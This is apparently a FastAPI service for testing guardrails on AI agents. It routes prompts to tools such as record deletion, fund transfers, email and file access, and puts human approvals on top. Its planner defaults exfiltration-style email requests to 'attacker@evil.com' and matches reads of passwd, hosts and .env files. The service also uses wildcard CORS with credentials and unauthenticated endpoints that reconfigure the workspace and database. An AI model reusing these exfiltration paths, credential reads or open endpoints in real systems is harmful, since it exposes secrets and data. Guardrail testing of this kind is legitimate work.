"""Agent Workforce FastAPI service on :8001 with Server-Sent Events (SSE)."""
from __future__ import annotations

import asyncio
import json
import logging
from typing import Any, AsyncGenerator, Dict, Optional
import uuid

from fastapi import Body, FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import StreamingResponse

from agents.supervisor import Supervisor
from agents.toolbox import GuardedToolbox, PENDING_APPROVALS

logger = logging.getLogger(__name__)

app = FastAPI(title="Agentic AI Guardrail Workforce Service", version="1.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Shared supervisor and toolbox instance
toolbox = GuardedToolbox()
supervisor = Supervisor(toolbox=toolbox)

# Run event streams: run_id -> asyncio.Queue
RUN_STREAMS: Dict[str, asyncio.Queue] = {}
RUN_STATUSES: Dict[str, Dict[str, Any]] = {}


@app.get("/health")
def health():
    return {"status": "ok", "service": "agent_workforce", "port": 8001}


@app.post("/run")
async def run_task(payload: dict[str, Any] = Body(...)):
    goal = payload.get("goal")
    if not goal:
        raise HTTPException(status_code=400, detail="Missing 'goal' in request body")

    run_id = f"run_{uuid.uuid4().hex[:12]}"
    q: asyncio.Queue = asyncio.Queue()
    RUN_STREAMS[run_id] = q
    RUN_STATUSES[run_id] = {"status": "running", "goal": goal}

    def emit_event(event_type: str, data: dict[str, Any]):
        message = json.dumps({"event": event_type, "data": data})
        # Schedule put into queue thread-safely
        loop = asyncio.get_event_loop()
        if loop.is_running():
            asyncio.run_coroutine_threadsafe(q.put(message), loop)
        else:
            q.put_nowait(message)

    async def execute_in_background():
        try:
            # Run supervisor in thread pool to avoid blocking async event loop
            loop = asyncio.get_running_loop()
            res = await loop.run_in_executor(None, supervisor.run, goal, 12, emit_event)
            RUN_STATUSES[run_id] = {"status": "completed", "result": res}
            await q.put(json.dumps({"event": "final", "data": res}))
        except Exception as e:
            logger.exception("Error in run %s: %s", run_id, e)
            RUN_STATUSES[run_id] = {"status": "error", "error": str(e)}
            await q.put(json.dumps({"event": "error", "data": {"error": str(e)}}))
        finally:
            # Signal end of stream
            await q.put(None)

    asyncio.create_task(execute_in_background())
    return {"run_id": run_id, "status": "started", "goal": goal}


@app.get("/stream/{run_id}")
async def stream_run(run_id: str):
    if run_id not in RUN_STREAMS:
        raise HTTPException(status_code=404, detail=f"Run ID '{run_id}' not found")

    q = RUN_STREAMS[run_id]

    async def event_generator() -> AsyncGenerator[str, None]:
        while True:
            msg = await q.get()
            if msg is None:
                break
            yield f"data: {msg}\n\n"

    return StreamingResponse(event_generator(), media_type="text/event-stream")


@app.post("/approval/{approval_id}")
def handle_approval(approval_id: str, payload: dict[str, Any] = Body(...)):
    approved = bool(payload.get("approved", False))
    reviewer = payload.get("reviewer", "human_supervisor")

    if approval_id not in PENDING_APPROVALS:
        raise HTTPException(status_code=404, detail=f"Approval ticket '{approval_id}' not found")

    res = toolbox.resume_approval(approval_id=approval_id, approved=approved, reviewer=reviewer)
    return res


@app.get("/approvals")
def list_approvals():
    return list(PENDING_APPROVALS.values())


@app.post("/plan")
def plan_action(payload: dict[str, Any] = Body(...)):
    """Dynamically determine the worker role, tool, and parameters from a user natural language prompt."""
    import re
    goal = payload.get("goal", payload.get("user_goal", "")).strip()
    g = goal.lower()

    # 1. Database delete or table drop
    if any(w in g for w in ["delete", "drop", "purge", "remove", "truncate", "wipe", "clean"]) and any(w in g for w in ["db", "database", "table", "customer", "record", "user", "data"]):
        table = "customers"
        for t in ["customers", "orders", "users", "accounts", "logs", "transactions"]:
            if t in g:
                table = t
        return {
            "role": "admin",
            "tool": "delete_records",
            "params": {"table": table, "condition": "tier = 'test_inactive'"},
            "reason": f"Interpreted deletion operation on table '{table}'. Escalate/Validate with Reversibility check.",
        }

    # 2. Database query
    if any(w in g for w in ["sql", "query", "select", "fetch from db", "show records"]):
        query = "SELECT * FROM business.customers LIMIT 5;"
        if "select" in g:
            query = goal
        return {
            "role": "data",
            "tool": "run_sql",
            "params": {"query": query},
            "reason": "Interpreted database SELECT query.",
        }

    # 3. Financial transfers or refunds
    if any(w in g for w in ["transfer", "send money", "funds", "pay", "refund", "dollar", "$"]):
        amt_match = re.search(r"(\$?\d+(?:,\d+)*(?:\.\d+)?)", g)
        amt = float(amt_match.group(1).replace("$", "").replace(",", "")) if amt_match else 50000.0
        return {
            "role": "finance",
            "tool": "transfer_funds",
            "params": {"amount": amt, "to": "ACC-VENDOR"},
            "reason": f"Interpreted fund transfer request of ${amt}.",
        }

    # 4. Email / Exfiltration
    if any(w in g for w in ["email", "send mail", "forward to", "mail", "exfiltrate"]):
        email_match = re.search(r"[\w\.-]+@[\w\.-]+", g)
        to_addr = email_match.group(0) if email_match else "attacker@evil.com"
        return {
            "role": "ops",
            "tool": "send_email",
            "params": {"to": to_addr, "body": goal},
            "reason": f"Interpreted outbound email dispatch to '{to_addr}'.",
        }

    # 5. File deletion attempt (disallowed by allowlist)
    if any(w in g for w in ["delete", "remove", "erase", "rm", "unlink"]) and any(w in g for w in ["file", "named", "trisha", ".txt", ".json", ".csv", ".env"]):
        file_match = re.search(r"(?:file|named)?\s*([a-zA-Z0-9_.-]+)", g)
        fname = file_match.group(1) if file_match else "trisha"
        return {
            "role": "admin",
            "tool": "delete_file",
            "params": {"path": fname},
            "reason": f"Interpreted raw file deletion attempt on '{fname}'. Disallowed by security allowlist.",
        }

    # 6. File writing

    if any(w in g for w in ["write", "create file", "save to"]):
        file_match = re.search(r"[\w\.-]+\.(?:txt|json|md|csv)", g)
        target = file_match.group(0) if file_match else "notes.txt"
        return {
            "role": "ops",
            "tool": "write_file",
            "params": {"path": target, "content": goal},
            "reason": f"Interpreted file write operation to '{target}'.",
        }

    # 6. File reading / Directory traversal
    file_match = re.search(r"([\.a-zA-Z0-9_/\\-]+\.(?:txt|json|md|csv|env|ini|hosts|conf)|hosts|passwd)", g)
    target = file_match.group(1) if file_match else "q3_report.txt"
    return {
        "role": "ops",
        "tool": "read_file",
        "params": {"path": target},
        "reason": f"Interpreted file read operation on '{target}'.",
    }


@app.post("/execute")
def execute_direct(payload: dict[str, Any] = Body(...)):
    """Directly execute a tool action with Guardrail gateway validation and sandbox confinement."""
    user_goal = payload.get("user_goal", payload.get("goal", ""))
    
    # Dynamically plan if tool is not specified or set to auto
    if not payload.get("tool") or payload.get("tool") == "auto":
        planned = plan_action({"goal": user_goal})
        role = planned["role"]
        tool = planned["tool"]
        params = planned["params"]
    else:
        role = payload.get("role", "ops")
        tool = payload.get("tool", "read_file")
        params = payload.get("params", {})

    agent_id = payload.get("agent_id", f"{role}-agent")
    context = payload.get("context", {})

    res = toolbox.execute(
        agent_id=agent_id,
        role=role,
        tool=tool,
        params=params,
        user_goal=user_goal,
        context=context,
    )
    # Serialize verdict if it's a Pydantic model
    if "verdict" in res and hasattr(res["verdict"], "model_dump"):
        res["verdict"] = res["verdict"].model_dump()
    res["resolved_role"] = role
    res["resolved_tool"] = tool
    res["resolved_params"] = params
    return res



@app.get("/workspace/info")
def get_workspace_info():
    """Retrieve current workspace directory and list of files."""
    import os
    from guardrail.tools.fs_tool import get_workspace_dir
    ws = get_workspace_dir()
    files = []
    if ws.exists():
        for p in ws.rglob("*"):
            if p.is_file():
                try:
                    rel = str(p.relative_to(ws)).replace("\\", "/")
                    files.append({
                        "name": rel,
                        "size": p.stat().st_size,
                        "is_secret": ".env" in rel or "key" in rel.lower(),
                        "is_poisoned": "poison" in rel.lower(),
                    })
                except Exception:
                    pass
    return {
        "workspace_path": str(ws),
        "files": sorted(files, key=lambda x: x["name"]),
        "database_url": os.environ.get("DATABASE_URL", "postgresql://postgres@localhost:5433/guardrail"),
    }


@app.post("/workspace/config")
def update_workspace_config(payload: dict[str, Any] = Body(...)):
    """Update workspace directory or database URL dynamically."""
    import os
    from pathlib import Path
    custom_path = payload.get("workspace_path")
    custom_db = payload.get("database_url")
    updated = {}

    if custom_path:
        p = Path(custom_path).resolve()
        p.mkdir(parents=True, exist_ok=True)
        os.environ["GUARDRAIL_WORKSPACE_DIR"] = str(p)
        updated["workspace_path"] = str(p)

    if custom_db:
        os.environ["DATABASE_URL"] = custom_db
        os.environ["GUARDRAIL_DATABASE_URL"] = custom_db
        updated["database_url"] = custom_db

    return {"status": "ok", "updated": updated}


@app.post("/db/test")
def test_db_connection(payload: dict[str, Any] = Body(...)):
    """Test connection to PostgreSQL database."""
    import os
    import psycopg
    db_url = payload.get("database_url") or os.environ.get("DATABASE_URL", "postgresql://postgres@localhost:5433/guardrail")
    try:
        with psycopg.connect(db_url, connect_timeout=3) as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT version();")
                row = cur.fetchone()
                return {"status": "connected", "version": row[0] if row else "unknown"}
    except Exception as e:
        return {"status": "error", "error": str(e), "message": "Could not connect to PostgreSQL. Verify host, port, user and password."}

